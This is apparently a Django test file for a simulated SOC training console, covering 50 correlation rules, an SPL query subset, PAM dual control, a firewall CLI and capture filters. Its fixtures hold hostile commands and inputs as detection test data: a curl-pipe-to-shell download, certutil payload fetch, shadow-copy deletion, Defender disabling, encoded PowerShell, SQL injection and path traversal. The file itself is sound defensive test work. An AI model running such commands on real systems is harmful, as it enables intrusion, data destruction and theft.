"""SOC console surfaces: 50 correlation rules, the deeper SPL subset, PAM, the PAN-OS style CLI, capture filters,
cloud posture and compliance. Rules and views are computed from logs; none of them may clear a graded objective."""
from __future__ import annotations

import uuid

from django.test import TestCase

from apps.vmware_sim import soc_correlation as corr
from apps.vmware_sim import soc_engine as se
from apps.vmware_sim import soc_surfaces as surf

B = "A" * 40


def rows(n=1, *, vary="", step=1, **fields):
    out = []
    for i in range(n):
        row = {"id": f"L-{i}", "time": f"2026-10-26T10:{(i * step) // 60:02d}:{(i * step) % 60:02d}Z", "host": "h1", "source": "s",
               "message": "m", **fields}
        if vary:
            row[vary] = f"{vary}-{i}"
        out.append(row)
    return out


# rule id -> events that must make it fire
POSITIVE = {
    "CR-001": rows(5, event="ssh_login", outcome="failure", src_ip="203.0.113.9"),
    "CR-002": rows(event="ssh_login", outcome="success", method="password", src_ip="203.0.113.9"),
    "CR-003": rows(4, vary="user", event="signin", outcome="failure", src_ip="203.0.113.9"),
    "CR-004": rows(5, event="4625", user="bob"),
    "CR-005": rows(event="ssh_login", outcome="success", user="root"),
    "CR-006": rows(3, event="mfa", outcome="denied", user="bob"),
    "CR-007": rows(2, vary="src_ip", event="signin", outcome="success", user="bob"),
    "CR-008": rows(event="vpn_login", outcome="success", src_ip="203.0.113.9"),
    "CR-009": rows(event="4728"),
    "CR-010": rows(message="useradd -G wheel x"),
    "CR-011": rows(3, vary="host", event="4624", user="bob"),
    "CR-012": rows(event="1102"),
    "CR-013": rows(message="powershell.exe -enc SQBFAFgA"),
    "CR-014": rows(process="powershell.exe", parent="winword.exe"),
    "CR-015": rows(message="handle to lsass.exe opened"),
    "CR-016": rows(event="7045"),
    "CR-017": rows(message="schtasks /create /tn x"),
    "CR-018": rows(message="vssadmin delete shadows /all"),
    "CR-019": rows(event="rename"),
    "CR-020": rows(20, event="file"),
    "CR-021": rows(message="certutil -urlcache -f http://x/a.exe"),
    "CR-022": rows(message="curl http://x/a.sh | sh"),
    "CR-023": rows(event="persistence"),
    "CR-024": rows(process="bash", parent="nginx"),
    "CR-025": rows(event="usb"),
    "CR-026": rows(event="av"),
    "CR-027": rows(message="Set-MpPreference -DisableRealtimeMonitoring 1"),
    "CR-028": rows(message="psexec \\\\srv cmd"),
    "CR-029": rows(6, vary="dst_port", event="deny", src_ip="203.0.113.9"),
    "CR-030": rows(10, event="deny", src_ip="203.0.113.9"),
    "CR-031": rows(event="allow", dst_port="4444"),
    "CR-032": rows(event="allow", bytes_out="900000000"),
    "CR-033": rows(dst_port="3389", src_ip="203.0.113.9"),
    "CR-034": rows(2, vary="host", event="ssh_login", outcome="success", src_ip="10.0.0.5"),
    "CR-035": rows(20, vary="domain", event="dns"),
    "CR-036": rows(event="dns", domain=B + ".evil.example"),
    "CR-037": rows(8, step=60, event="web", domain="c2.example"),
    "CR-038": rows(event="web", message="GET http://x/update.exe 200"),
    "CR-039": rows(message="GET /items?id=1 union select password"),
    "CR-040": rows(message="GET /../../etc/passwd"),
    "CR-041": rows(event="waf"),
    "CR-042": rows(10, event="web", src_ip="203.0.113.9", message="GET /admin 404"),
    "CR-043": rows(event="ids"),
    "CR-044": rows(3, event="delivered", msgid="M-1"),
    "CR-045": rows(event="mailrule"),
    "CR-046": rows(event="api", message="CreateAccessKey for bob"),
    "CR-047": rows(message="StopLogging on org-trail"),
    "CR-048": rows(message="PutBucketAcl public-read"),
    "CR-049": rows(event="db", message="COPY customers TO stdout"),
    "CR-050": rows(event="health", message="collector down"),
}
BENIGN = rows(3, event="web", domain="intranet.corp.example", message="GET /wiki 200", user="ann", src_ip="10.0.0.8", outcome="success")


class CorrelationRuleTests(TestCase):
    def test_there_are_fifty_and_each_fires_on_its_events_only(self):
        self.assertEqual(len(corr.RULES), 50)
        self.assertEqual(sorted(POSITIVE), [r["id"] for r in corr.RULES])
        for rule in corr.RULES:
            with self.subTest(rule=rule["id"]):
                self.assertTrue(corr.evaluate(rule, POSITIVE[rule["id"]], se.run_soc_query))
                self.assertEqual(corr.evaluate(rule, BENIGN, se.run_soc_query), [])

    def test_a_threshold_needs_its_events_inside_the_window(self):
        rule = corr.RULES[0]
        spread = [dict(r, time=f"2026-10-26T{h:02d}:00:00Z") for h, r in enumerate(POSITIVE["CR-001"])]
        self.assertEqual(corr.evaluate(rule, spread, se.run_soc_query), [])
        self.assertEqual(corr.evaluate(rule, POSITIVE["CR-001"][:4], se.run_soc_query), [])


class SplTests(TestCase):
    LOGS = [{"time": f"2026-10-26T10:{m:02d}:00Z", "host": h, "user": u, "bytes_out": str(b), "message": f"from 203.0.113.{m}"}
            for m, h, u, b in ((0, "a", "ann", 9), (1, "a", "bob", 10), (7, "b", "bob", 100), (12, "b", "bob", 1))]

    def q(self, query):
        return se.run_soc_query(self.LOGS, query)

    def test_stats_functions_top_rare_timechart_table_rex(self):
        self.assertEqual(self.q("| stats sum(bytes_out) as total, dc(user) max(bytes_out)"),
                         [{"total": 120, "dc(user)": 2, "max(bytes_out)": 100}])
        self.assertEqual(self.q("| stats count by user")[0], {"user": "bob", "count": 3})
        self.assertEqual(self.q("| top 1 user"), [{"user": "bob", "count": 3, "percent": "75.000000"}])
        self.assertEqual(self.q("| rare limit=1 user")[0]["user"], "ann")
        self.assertEqual([r["count"] for r in self.q("| timechart span=5m count")], [2, 1, 1])
        self.assertEqual(self.q("user=ann | table user, host"), [{"user": "ann", "host": "a"}])
        self.assertEqual(self.q('user=ann | rex "from (?<ip>\\S+)" | table ip'), [{"ip": "203.0.113.0"}])
        self.assertEqual([r["bytes_out"] for r in self.q("| sort bytes_out")], ["1", "9", "10", "100"])

    def test_what_is_not_modelled_is_refused(self):
        for bad in ("| stats median(bytes_out)", "| eval x=1", "| timechart span=banana count", '| rex "(a+)+(?<x>b)"',
                    '| rex "no group"', "| stats sum", "| top"):
            with self.subTest(query=bad):
                self.assertRaises(se.SocQueryError, self.q, bad)


class SurfaceActionTests(TestCase):
    def setUp(self):
        self.sid = str(uuid.uuid4())
        se.get_state(self.sid, "soc-legacy-surfaces")
        self.act("login")
        self.addCleanup(se.drop_session, self.sid)

    def act(self, action, **payload):
        return se.apply_action(self.sid, action, payload)

    def state(self):
        return se.get_state(self.sid)["state"]

    def test_views_are_computed_from_the_logs(self):
        views = self.state()["surfaces"]
        self.assertEqual(len(views["correlation"]), 50)
        self.assertIn("198.51.100.23", [p["ip"] for p in views["threat_map"]["points"]])
        self.assertFalse(any(p["ip"].startswith("10.") for p in views["threat_map"]["points"]))
        self.assertEqual({f["id"] for f in views["frameworks"]}, {"cis", "nist", "pci"})

    def test_pam_needs_an_approval_by_someone_else(self):
        self.assertIn("approved access request", self.act("start_pam_session", target="LINUX-DB-01")["error"])
        rid = self.act("pam_request", target="LINUX-DB-01", reason="INC-1")["request"]["id"]
        user = self.state()["session"]["user"]
        self.assertIn("Dual control", self.act("pam_decide", id=rid, decision="approve", approver=user)["error"])
        self.assertTrue(self.act("pam_decide", id=rid, decision="approve", approver="shift-lead")["ok"])
        session = self.act("start_pam_session", target="LINUX-DB-01")["session"]
        self.assertTrue(self.act("pam_command", id=session["id"], command="rm -rf /var/lib")["ok"])
        self.assertEqual(self.state()["pam_sessions"][0]["suspicious"], 1)
        self.assertTrue(self.act("end_pam_session", id=session["id"])["ok"])
        self.assertFalse(self.act("pam_command", id=session["id"], command="ls")["ok"])
        self.assertFalse(self.act("start_pam_session", target="LINUX-DB-01")["ok"], "an approval is used once")
        self.assertFalse(self.act("end_pam_session", id="PSM-nope")["ok"])

    def cli(self, line):
        return self.act("panos_cli", line=line)

    def test_firewall_changes_take_effect_on_commit_only(self):
        probe = "test security-policy-match from trust to untrust source 10.0.0.5 destination 8.8.8.8 protocol 6 destination-port 80 application web-browsing"
        self.assertEqual(self.cli(probe)["output"], "No rule matched")
        self.cli("configure")
        self.assertTrue(self.cli("set rulebase security rules Web from trust to untrust source any destination any "
                                 "application web-browsing service application-default action allow")["ok"])
        self.cli("exit")
        self.assertEqual(self.cli(probe)["output"], "No rule matched")
        self.cli("configure")
        self.assertEqual(self.cli("commit")["output"], "Configuration committed successfully")
        self.cli("exit")
        self.assertIn('"Web; index: 3"', self.cli(probe)["output"])

    def test_firewall_refuses_what_it_does_not_model(self):
        self.assertIn("Unknown command", self.cli("request restart system")["output"])
        self.cli("configure")
        self.assertIn("not a valid reference", self.cli("set rulebase security rules X from mars")["output"])
        self.assertIn("Invalid syntax", self.cli("set rulebase security rules X log-setting default")["output"])
        self.cli("set rulebase security rules Half from trust")
        res = self.cli("commit")
        self.assertFalse(res["ok"])
        self.assertIn("is missing", res["output"])

    def test_capture_filters(self):
        self.assertIn("syntax error", self.act("start_pcap", filter="host and")["error"])
        self.assertIn("syntax error", self.act("start_pcap", filter="vlan 4")["error"])
        flow = {"src": "10.0.0.1", "dst": "203.0.113.9", "port": "443", "proto": "tcp"}
        self.assertTrue(surf.bpf("tcp and dst host 203.0.113.9 and port 443")(flow))
        self.assertFalse(surf.bpf("src host 203.0.113.9")(flow))
        self.assertTrue(surf.bpf("udp or not port 53")(flow))
        cap = self.act("start_pcap", filter="port 1")["pcap"]
        self.assertEqual(self.act("stop_pcap", id=cap["id"])["pcap"]["packets"], 0)

    def test_compliance_follows_remediation_and_entitlements_keep_what_is_used(self):
        score = lambda: {f["id"]: f["score_pct"] for f in self.state()["surfaces"]["frameworks"]}
        before = score()
        self.assertTrue(self.act("cspm_remediate", id="CSPM-001:acme-exports")["ok"])
        self.assertGreater(score()["pci"], before["pci"])
        self.assertFalse(self.act("cspm_remediate", id="CSPM-001:acme-exports")["ok"])
        self.assertFalse(self.act("ciem_revoke", identity="ci-deployer", permission="iam:PassRole")["ok"])
        self.assertTrue(self.act("ciem_revoke", identity="ci-deployer", permission="iam:CreateUser")["ok"])

    def test_collapsing_every_event_into_one_row_does_not_count_as_a_hunt(self):
        logs = [{"message": "from 203.0.113.55"}, {"message": "nothing here"}]
        self.assertFalse(se._collapse_isolates(logs, "* | stats values(message)", "203.0.113.55"))
        self.assertTrue(se._collapse_isolates(logs, '"203.0.113.55" | stats values(message)', "203.0.113.55"))
